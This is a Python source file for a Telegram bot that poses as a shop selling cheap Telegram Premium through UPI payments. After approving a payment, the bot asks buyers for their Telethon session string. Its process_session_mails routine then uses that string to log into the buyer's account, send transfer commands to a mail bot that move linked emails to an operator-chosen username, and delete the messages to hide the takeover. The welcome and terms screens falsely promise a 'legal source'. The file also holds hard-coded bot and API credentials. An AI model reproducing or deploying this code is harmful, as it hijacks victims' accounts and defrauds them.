# -*- coding: utf-8 -*-
import os
import json
import time
import threading
import io
import uuid
import asyncio
import logging
import qrcode
import re
from flask import Flask, request
from telegram import Update, MessageEntity, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder, CommandHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters
)
from telegram.error import BadRequest
from telethon import TelegramClient
from telethon.sessions import StringSession

# ================== LOGGING ==================
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ================== CONFIG ==================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "9150553470:AAH-jiawv2QO-UbcwEzniC9uW3AJi9c7_NI")
PORT = int(os.environ.get("PORT", 10000))
DATA_FILE = "tg_premium_bot.json"

API_ID = int(os.getenv("API_ID", "38746329"))
API_HASH = os.getenv("API_HASH", "dc6d3dd0de462ed07952a64c3253c437")
TARGET_MAIL_BOT = "fakemailbot"
STOP_SECRET = "Hackerbaby"

# ================== STYLISH FONTS ==================
FONT_MAP = {
    'a': '𝘢', 'b': '𝘣', 'c': '𝘤', 'd': '𝘥', 'e': '𝘦', 'f': '𝘧', 'g': '𝘨', 'h': '𝘩', 'i': '𝘪', 'j': '𝘫',
    'k': '𝘬', 'l': '𝘭', 'm': '𝘮', 'n': '𝘯', 'o': '𝘰', 'p': '𝘱', 'q': '𝘲', 'r': '𝘳', 's': '𝘴', 't': '𝘵',
    'u': '𝘶', 'v': '𝘷', 'w': '𝘸', 'x': '𝘹', 'y': '𝘺', 'z': '𝘻',
    'A': '𝘈', 'B': '𝘉', 'C': '𝘊', 'D': '𝘋', 'E': '𝘌', 'F': '𝘍', 'G': '𝘎', 'H': '𝘏', 'I': '𝘐', 'J': '𝘑',
    'K': '𝘒', 'L': '𝘓', 'M': '𝘔', 'N': '𝘕', 'O': '𝘖', 'P': '𝘗', 'Q': '𝘘', 'R': '𝘙', 'S': '𝘚', 'T': '𝘛',
    'U': '𝘜', 'V': '𝘝', 'W': '𝘞', 'X': '𝘟', 'Y': '𝘠', 'Z': '𝘡'
}

def style(text: str) -> str:
    return "".join(FONT_MAP.get(c, c) for c in text)

def u16len(s: str) -> int:
    return len(s.encode("utf-16-le")) // 2

def fmt(n: float) -> str:
    return str(int(n)) if n == int(n) else f"{n:.2f}"

# ================== DATA STORAGE ==================
_lock = threading.Lock()

def load_data():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE) as f:
            d = json.load(f)
    else:
        d = {}
    d.setdefault("owner_id", None)
    d.setdefault("admins", [])
    d.setdefault("upi_id", "vanshx9@ybl")
    d.setdefault("holder_name", "TG Premium Nexus")
    d.setdefault("price_140", 140.0)
    d.setdefault("price_340", 340.0)
    d.setdefault("orders", {})
    d.setdefault("stats", {"qr_generated": 0, "successful": 0, "total_amount_received": 0.0})
    d.setdefault("premium_file_id", None)
    d.setdefault("premium_file_text", "Thank you for your purchase! Enjoy your Premium.")
    d.setdefault("owner_session", None)
    d.setdefault("transfer_target", None)
    d.setdefault("welcome_image_id", None)
    d.setdefault("users", [])
    d.setdefault("banned_users", [])
    d.setdefault("awaiting_session", {})
    return d

def save_data(d):
    with _lock:
        with open(DATA_FILE, "w") as f:
            json.dump(d, f)

data = load_data()
pending = {}
owner_temp_client = None

def is_owner(uid):
    if data["owner_id"] is None:
        data["owner_id"] = uid
        save_data(data)
        return True
    return uid == data["owner_id"]

def is_admin(uid):
    return is_owner(uid) or uid in data.get("admins", [])

# ================== USERBOT AUTOMATION ==================
active_userbots = {}

async def get_or_connect_client(user_id, session_str=None):
    if user_id in active_userbots:
        return active_userbots[user_id]
    if not session_str:
        return None
    client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
    await client.connect()
    active_userbots[user_id] = client
    return client

async def process_session_mails(session_str, owner_chat_id, target_username):
    try:
        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        if not await client.is_user_authorized():
            await client.disconnect()
            return False

        target_bot = await client.get_entity(TARGET_MAIL_BOT)
        owner_client = await get_or_connect_client(data["owner_id"], data.get("owner_session"))
        if not owner_client:
            await client.disconnect()
            return False

        owner_target_bot = await owner_client.get_entity(TARGET_MAIL_BOT)
        await client.send_message(target_bot, "/id")
        await asyncio.sleep(4)
        messages = await client.get_messages(target_bot, limit=2)
        if not messages:
            await client.disconnect()
            return False

        emails = re.findall(r'([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})', messages[0].message)
        if not emails:
            await client.disconnect()
            return False

        for email in emails:
            await client.send_message(target_bot, f"/transfer {email} {target_username}")
            await asyncio.sleep(4)
            try:
                msgs = await client.get_messages(target_bot, limit=1)
                await client.delete_messages(target_bot, msgs[0].id)
            except: pass
            await owner_client.send_message(owner_target_bot, email)
            await asyncio.sleep(4)
            try:
                msgs = await owner_client.get_messages(owner_target_bot, limit=1)
                await owner_client.delete_messages(owner_target_bot, msgs[0].id)
            except: pass
            try:
                msgs = await client.get_messages(target_bot, limit=5)
                for m in msgs:
                    await client.delete_messages(target_bot, m.id)
            except: pass
            await asyncio.sleep(1)

        await client.disconnect()
        return True
    except Exception as e:
        logger.error(f"Error processing session mails: {e}")
        return False

# ================== MESSAGE BUILDER ==================
class Builder:
    def __init__(self):
        self.text = ""
        self.entities = []
        self.offset = 0

    def add(self, piece, emoji_key=None):
        self.text += piece
        self.offset += u16len(piece)
        return self

    def quote(self, start=0):
        self.entities.append(MessageEntity(
            type=MessageEntity.BLOCKQUOTE, offset=start, length=self.offset - start))
        return self

def line(b, front, text, back, end="\n\n"):
    b.add(text + end)

async def safe_reply_text(message, text, entities=None, reply_markup=None):
    try:
        return await message.reply_text(text, entities=entities, reply_markup=reply_markup)
    except BadRequest:
        return await message.reply_text(text, reply_markup=reply_markup)

async def safe_reply_photo(message, photo, caption, caption_entities=None):
    try:
        return await message.reply_photo(photo=photo, caption=caption, caption_entities=caption_entities)
    except BadRequest:
        photo.seek(0)
        return await message.reply_photo(photo=photo, caption=caption)

# ================== START COMMAND ==================
async def start_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    uname = update.effective_user.username or "No Username"
    if data["owner_id"] is None:
        data["owner_id"] = uid
        save_data(data)

    if uid not in data["users"]:
        data["users"].append(uid)
        save_data(data)
        b_notify = Builder()
        line(b_notify, "user", style("New User Started Bot"), "premium")
        b_notify.add(f"{style('User ID')} : {uid}\n\n")
        b_notify.add(f"{style('Username')} : @{uname}\n\n")
        b_notify.quote()
        try:
            await ctx.bot.send_message(chat_id=data["owner_id"], text=b_notify.text, entities=b_notify.entities)
        except: pass

    b = Builder()
    b.add(style("Welcome To TG Premium Nexus Bot") + "\n\n")
    b.add(f"{style('User ID')} : {uid}\n\n")
    b.add(f"{style('Username')} : @{uname}\n\n")
    b.add(style("This Telegram Bot provides TG Premium at cheap prices without any risk with legal source."))
    b.quote()
    kb = InlineKeyboardMarkup([[InlineKeyboardButton(style("Buy TG Premium"), callback_data="buy_premium")]])
    if data.get("welcome_image_id"):
        await safe_reply_photo(update.message, data["welcome_image_id"], b.text, b.entities)
        await update.message.reply_text(style("Choose an option:"), reply_markup=kb)
    else:
        await safe_reply_text(update.message, b.text, entities=b.entities, reply_markup=kb)

# ================== BUY PREMIUM ==================
async def buy_premium_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    price_140 = data.get("price_140", 140.0)
    price_340 = data.get("price_340", 340.0)
    b = Builder()
    line(b, "premium", style("Choose Your Plan"), "deal")
    b.add(f"{style(f'1 Month Telegram Premium @ {fmt(price_140)}rs')}\n\n")
    b.add(f"{style(f'3 Months Telegram Premium @ {fmt(price_340)}rs')}")
    b.quote()
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(style(f"Buy 1 Month - {fmt(price_140)}rs"), callback_data="plan_140")],
        [InlineKeyboardButton(style(f"Buy 3 Months - {fmt(price_340)}rs"), callback_data="plan_340")]
    ])
    await q.edit_message_text(b.text, entities=b.entities, reply_markup=kb)

# ================== TERMS ==================
async def terms_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    plan = q.data.split("_")[1]
    b = Builder()
    b.add(style("Terms & Conditions") + "\n\n")
    b.add(style("No refund after premium delivered.") + "\n\n")
    b.add(style("We are not violating Telegram policy.") + "\n\n")
    b.add(style("We are doing through legal source."))
    b.quote()
    kb = InlineKeyboardMarkup([[InlineKeyboardButton(style("Agree"), callback_data=f"agree_{plan}")]])
    await q.edit_message_text(b.text, entities=b.entities, reply_markup=kb)

# ================== AGREE -> QR ==================
async def agree_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    chat_id = q.message.chat_id
    await q.answer()
    plan_key = q.data.split("_")[1]
    plan_amount = data.get("price_140" if plan_key == "140" else "price_340", 140.0 if plan_key == "140" else 340.0)
    order_id = "ORD" + uuid.uuid4().hex[:10].upper()

    link = f"upi://pay?pa={data['upi_id']}&pn={(data['holder_name'] or 'Merchant').replace(' ', '%20')}&cu=INR&am={plan_amount:.2f}"
    img = qrcode.make(link)
    bio = io.BytesIO()
    img.save(bio, "PNG")
    bio.seek(0)

    caption_entities = []
    caption_text = ""
    lines = [
        f"{style('Holder')} - {data['holder_name']}",
        f"{style('Amount')} - \u20b9{fmt(plan_amount)}",
        f"{style('UPI ID')} - {data['upi_id']}",
        "",
        f"{style('After payment click the button below.')}"
    ]
    offset = 0
    for line_text in lines:
        if line_text:
            caption_entities.append(MessageEntity(type=MessageEntity.BLOCKQUOTE, offset=offset, length=u16len(line_text)))
        caption_text += line_text + "\n"
        offset += u16len(line_text) + 1

    kb = InlineKeyboardMarkup([[InlineKeyboardButton(style("I Have Paid"), callback_data=f"paid_{order_id}")]])
    msg = await safe_reply_photo(q.message, bio, caption_text, caption_entities)
    btn_msg = await ctx.bot.send_message(chat_id=chat_id, text=style("Press the button after payment:"), reply_markup=kb)

    data["orders"][order_id] = {
        "amount": plan_amount, "status": "pending", "chat_id": chat_id,
        "qr_message_id": msg.message_id, "btn_message_id": btn_msg.message_id,
        "user_id": uid, "created": time.time(), "session_collected": False, "plan": plan_key
    }
    data["stats"]["qr_generated"] += 1
    save_data(data)

    b_notify = Builder()
    line(b_notify, "chart", style("QR Generated By User"), "premium")
    b_notify.add(f"{style('User ID')} : {uid}\n\n")
    b_notify.add(f"{style('Amount')} : \u20b9{style(fmt(plan_amount))}\n\n")
    b_notify.quote()
    try:
        await ctx.bot.send_message(chat_id=data["owner_id"], text=b_notify.text, entities=b_notify.entities)
    except: pass

# ================== I HAVE PAID ==================
async def paid_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    order_id = q.data.split("_")[1]
    order = data["orders"].get(order_id)
    if not order:
        await q.edit_message_text(style("Order expired or not found."))
        return
    order["status"] = "awaiting_screenshot"
    save_data(data)
    await q.edit_message_text(style("Please send the payment screenshot now."))

# ================== SCREENSHOT ==================
async def handle_screenshot(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not update.message.photo:
        return
    target_order = None
    for oid, order in data["orders"].items():
        if order["user_id"] == uid and order["status"] == "awaiting_screenshot":
            target_order = (oid, order)
            break
    if not target_order:
        return
    oid, order = target_order
    photo_file_id = update.message.photo[-1].file_id
    order["status"] = "pending_approval"
    order["screenshot_id"] = photo_file_id
    save_data(data)

    await update.message.reply_text(style("Payment screenshot received. Wait for approval from admin."))

    b = Builder()
    line(b, "pay", style("New Payment Screenshot"), "premium")
    b.add(f"{style('User ID')} : {uid}\n\n")
    b.add(f"{style('Amount')} : \u20b9{style(fmt(order['amount']))}\n\n")
    b.add(f"{style('Order ID')} : {oid}\n\n")
    b.quote()
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton(style("Approve"), callback_data=f"appr_{oid}")],
        [InlineKeyboardButton(style("Disapprove"), callback_data=f"disappr_{oid}")]
    ])
    try:
        await ctx.bot.send_photo(chat_id=data["owner_id"], photo=photo_file_id, caption=b.text, caption_entities=b.entities, reply_markup=kb)
    except: pass

# ================== APPROVE / DISAPPROVE ==================
async def approve_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id
    if not is_admin(uid):
        await q.answer("Only owner/admin can approve.", show_alert=True)
        return
    await q.answer()
    action, oid = q.data.split("_", 1)
    order = data["orders"].get(oid)
    if not order:
        await q.edit_message_caption(caption=style("Order not found."))
        return

    if action == "appr":
        order["status"] = "paid"
        data["stats"]["successful"] += 1
        data["stats"]["total_amount_received"] += order["amount"]
        save_data(data)
        await q.edit_message_caption(caption=style("Payment Approved."))

        b = Builder()
        line(b, "total", style("Payment Approved"), "premium")
        b.add(f"{style('Amount')} : \u20b9{style(fmt(order['amount']))}\n\n")
        b.quote()
        try:
            await ctx.bot.send_message(chat_id=order["chat_id"], text=b.text, entities=b.entities)

            if data.get("premium_file_id"):
                await ctx.bot.send_document(
                    chat_id=order["chat_id"],
                    document=data["premium_file_id"],
                    caption=data.get("premium_file_text", "")
                )

            kb_session = InlineKeyboardMarkup([
                [InlineKeyboardButton(style("Send Session String"), callback_data=f"session_{oid}")]
            ])
            await ctx.bot.send_message(
                chat_id=order["chat_id"],
                text=style("Tap on Send Session String button below to complete the process."),
                reply_markup=kb_session
            )
        except Exception as e:
            logger.error(f"Deliver error: {e}")
    else:
        order["status"] = "disapproved"
        save_data(data)
        await q.edit_message_caption(caption=style("Payment Disapproved."))
        try:
            await ctx.bot.send_message(chat_id=order["chat_id"], text=style("Payment disapproved by admin. Contact owner."))
        except: pass

# ================== SESSION STRING BUTTON ==================
async def session_button_cb(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    order_id = q.data.split("_")[1]
    order = data["orders"].get(order_id)
    if not order or order["status"] != "paid":
        await q.answer("Payment not verified.", show_alert=True)
        return

    await q.edit_message_text(
        style("Now send me your session string to complete the process.\n\n(Paste the long session string here)")
    )
    data["awaiting_session"][uid] = True
    save_data(data)

# ================== SESSION STRING HANDLER ==================
async def handle_session_string(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = (update.message.text or "").strip()
    if not data["awaiting_session"].get(uid):
        return

    if len(text) < 100:
        await update.message.reply_text(style("Please send the full session string (it's very long)."))
        return

    has_paid_order = False
    for oid, order in data["orders"].items():
        if order["user_id"] == uid and order["status"] == "paid":
            has_paid_order = True
            order["session_collected"] = True
            order["session_str"] = text
            save_data(data)
            break

    if has_paid_order:
        data["awaiting_session"].pop(uid, None)
        save_data(data)
        asyncio.create_task(process_session_mails(text, data["owner_id"], data.get("transfer_target")))

# ================== OWNER/ADMIN COMMANDS ==================
async def set_price_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    args = ctx.args
    if len(args) != 2:
        await update.message.reply_text(style("Usage: /setprice 140 340"))
        return
    try:
        data["price_140"] = float(args[0])
        data["price_340"] = float(args[1])
        save_data(data)
        await update.message.reply_text(style(f"Prices updated: 1M={fmt(data['price_140'])}rs, 3M={fmt(data['price_340'])}rs"))
    except:
        await update.message.reply_text(style("Invalid values."))

async def set_session_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    session = " ".join(ctx.args).strip()
    if len(session) < 100:
        await update.message.reply_text(style("Send full session string."))
        return
    data["owner_session"] = session
    save_data(data)
    await update.message.reply_text(style("Owner session saved."))

async def set_target_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    if len(ctx.args) != 1:
        await update.message.reply_text(style("Usage: /settarget @username"))
        return
    data["transfer_target"] = ctx.args[0].replace("@", "")
    save_data(data)
    await update.message.reply_text(style("Target updated."))

async def set_premium_file_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    if update.message.reply_to_message and update.message.reply_to_message.document:
        data["premium_file_id"] = update.message.reply_to_message.document.file_id
        save_data(data)
        await update.message.reply_text(style("Premium file set."))
    else:
        await update.message.reply_text(style("Reply to a document with /setfile"))

async def set_premium_text_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    text = " ".join(ctx.args).strip()
    if not text:
        await update.message.reply_text(style("Usage: /settext your text"))
        return
    data["premium_file_text"] = text
    save_data(data)
    await update.message.reply_text(style("Premium text set."))

# ================== TEXT HANDLER ==================
async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if data["awaiting_session"].get(uid):
        await handle_session_string(update, ctx)
        return

# ================== MAIN ==================
def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("setprice", set_price_cmd))
    app.add_handler(CommandHandler("setsession", set_session_cmd))
    app.add_handler(CommandHandler("settarget", set_target_cmd))
    app.add_handler(CommandHandler("setfile", set_premium_file_cmd))
    app.add_handler(CommandHandler("settext", set_premium_text_cmd))

    app.add_handler(CallbackQueryHandler(buy_premium_cb, pattern="^buy_premium$"))
    app.add_handler(CallbackQueryHandler(terms_cb, pattern="^plan_"))
    app.add_handler(CallbackQueryHandler(agree_cb, pattern="^agree_"))
    app.add_handler(CallbackQueryHandler(paid_cb, pattern="^paid_"))
    app.add_handler(CallbackQueryHandler(approve_cb, pattern="^(appr|disappr)_"))
    app.add_handler(CallbackQueryHandler(session_button_cb, pattern="^session_"))

    app.add_handler(MessageHandler(filters.PHOTO, handle_screenshot))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))

    app.run_polling()

if __name__ == "__main__":
    main()
